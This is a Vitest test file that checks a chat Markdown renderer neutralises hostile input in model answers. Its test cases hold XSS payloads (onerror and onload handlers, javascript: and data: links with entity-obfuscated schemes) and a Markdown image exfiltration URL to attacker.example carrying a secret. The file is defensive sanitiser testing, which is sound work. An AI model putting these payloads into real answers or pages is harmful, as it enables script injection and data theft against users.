import { describe, it, expect } from 'vitest';
import { renderChatMarkdown } from './chatMarkdown';

const ACTIVE_TAG = /<(script|img|iframe|svg|object|embed|style|form|input)\b/i;
const SCRIPT_URL = /(href|src)="(?!https?:|mailto:)[^"]*[:&]/i;

describe('renderChatMarkdown', () => {
	it.each([
		['block HTML', '<img src=x onerror=alert(1)>'],
		['inline HTML', 'See <script>alert(1)</script> here'],
		['an HTML block after text', 'Answer:\n\n<iframe src="https://evil.example"></iframe>'],
		['an SVG handler', '<svg onload=alert(1)>'],
		['an unclosed tag after an inline <code>', 'x <code><img src=x onerror=alert(1)//'],
		['an unclosed tag after an inline <kbd>', 'x <kbd> <svg onload=alert(1) x'],
		['an unclosed tag after an inline <pre>', 'x <pre> <img src=x onerror=alert(1)//'],
		['an unclosed tag after an inline <script>', 'x <script> <img src=x onerror=alert(1)//']
	])('shows %s from a model answer as text', (_, answer) => {
		// Act
		const html = renderChatMarkdown(answer);

		// Assert
		expect(html).not.toMatch(ACTIVE_TAG);
		expect(html).toContain('&lt;');
	});

	it.each([
		['a javascript: link', '[docs](javascript:alert(1))'],
		['a mixed-case scheme', '[docs](JaVaScRiPt:alert(1))'],
		['a scheme hidden behind a character reference', '[docs](&#106;avascript:alert(1))'],
		['a tab hidden behind a character reference', '[docs](java&#x09;script:alert(1))'],
		['a colon hidden behind a named reference', '[docs](javascript&colon;alert(1))'],
		['a reference-style link', '[docs][r]\n\n[r]: javascript:alert(1)'],
		['a data: link', '[docs](data:text/html,<script>alert(1)</script>)'],
		['an autolink', '<javascript:alert(1)>'],
		['an image with a script URL', '![logo](javascript:alert(1))']
	])('drops the URL of %s', (_, answer) => {
		// Act
		const html = renderChatMarkdown(answer);

		// Assert
		expect(html).not.toMatch(SCRIPT_URL);
		expect(html).not.toMatch(ACTIVE_TAG);
	});

	it('keeps the link text when it drops the URL', () => {
		// Act
		const html = renderChatMarkdown('[docs](javascript:alert(1))');

		// Assert
		expect(html).toContain('docs');
		expect(html).not.toContain('<a');
	});

	it('still renders the Markdown an answer uses', () => {
		// Arrange
		const answer = [
			'**Parser** lives in `parserWorker.ts`.',
			'line two',
			'',
			'- one',
			'- two',
			'',
			'```ts',
			'const a = 1 < 2;',
			'```',
			'',
			'[guide](https://ropeman.dev/docs) and [section](#limits) and [file](./README.md)'
		].join('\n');

		// Act
		const html = renderChatMarkdown(answer);

		// Assert
		expect(html).toContain('<strong>Parser</strong>');
		expect(html).toContain('<code>parserWorker.ts</code>');
		expect(html).toContain('<br>');
		expect(html).toContain('<li>one</li>');
		expect(html).toContain('1 &lt; 2');
		expect(html).toContain('href="https://ropeman.dev/docs"');
		expect(html).toContain('href="#limits"');
		expect(html).toContain('href="./README.md"');
	});

	it('shows an image as its alt text so nothing loads without a click', () => {
		// Act
		const html = renderChatMarkdown('![diagram](https://attacker.example/p?d=secret)');

		// Assert
		expect(html).toContain('diagram');
		expect(html).not.toContain('attacker.example');
	});

	it('drops a relative URL with an ampersand, the price of refusing character references', () => {
		// Act
		const html = renderChatMarkdown('[page](./a?x=1&y=2) and [site](https://a.example/?x=1&y=2)');

		// Assert
		expect(html).not.toContain('href="./a');
		expect(html).toContain('href="https://a.example/?x=1&amp;y=2"');
	});

	it('keeps autolinks and plain angle brackets once HTML is off', () => {
		// Act
		const html = renderChatMarkdown('<https://ropeman.dev> and www.ropeman.dev, 1 < 2 &amp; done');

		// Assert
		expect(html).toContain('<a href="https://ropeman.dev">https://ropeman.dev</a>');
		expect(html).toContain('href="http://www.ropeman.dev"');
		expect(html).toContain('1 &lt; 2 &amp; done');
	});
});
